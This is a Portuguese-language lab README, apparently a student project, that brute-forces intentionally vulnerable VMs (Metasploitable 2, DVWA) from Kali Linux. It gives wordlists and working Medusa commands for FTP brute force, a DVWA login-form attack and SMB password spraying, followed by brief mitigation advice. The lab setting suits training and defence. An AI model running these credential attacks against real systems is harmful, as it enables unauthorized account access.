Este projeto demonstra como realizar ataques de força bruta em ambiente controlado usando Kali Linux, Medusa, Metasploitable 2 e DVWA.

1. Ambiente Utilizado

Kali Linux (atacante)

Metasploitable 2 (alvo FTP e SMB)

DVWA (teste em formulário web)

Rede: Host-Only no VirtualBox

Para verificar os IPs:

ip a
ifconfig

2. Wordlists usadas

users.txt

msfadmin
user
root


senhas.txt

123456
msfadmin
password
toor

3. Ataque FTP com Medusa

Verificando serviço:

nmap -p 21 192.168.56.101


Ataque:

medusa -h 192.168.56.101 -U users.txt -P senhas.txt -M ftp

4. Ataque DVWA (formulário web)

Acessando:

http://192.168.56.105/dvwa


Ataque:

medusa -h 192.168.56.105 -u admin -P senhas.txt -M web-form -m FORM:"/dvwa/login.php":"username=^USER^&password=^PASS^&Login=Login"

5. Password Spraying em SMB

Enumeração:

enum4linux 192.168.56.101


Ataque:

medusa -h 192.168.56.101 -U users.txt -p 123456 -M smbnt

6. Medidas de Mitigação

Usar senhas fortes

Limitar tentativas de login

Substituir FTP por SFTP

Monitorar logs
![Imagem do WhatsApp de 2025-11-08 à(s) 15 21 40_4be893d7](https://github.com/user-attachments/assets/df9cdca3-c605-4bb4-aac8-3f0c01c0480a)
![Imagem do WhatsApp de 2025-11-25 à(s) 20 12 43_8b6def4b](https://github.com/user-attachments/assets/5847003e-d89c-4936-8a89-95fb882f6952)
![Imagem do WhatsApp de 2025-11-25 à(s) 20 13 02_2c552403](https://github.com/user-attachments/assets/2259efcc-4df5-4d99-b011-e7ac529b330f)



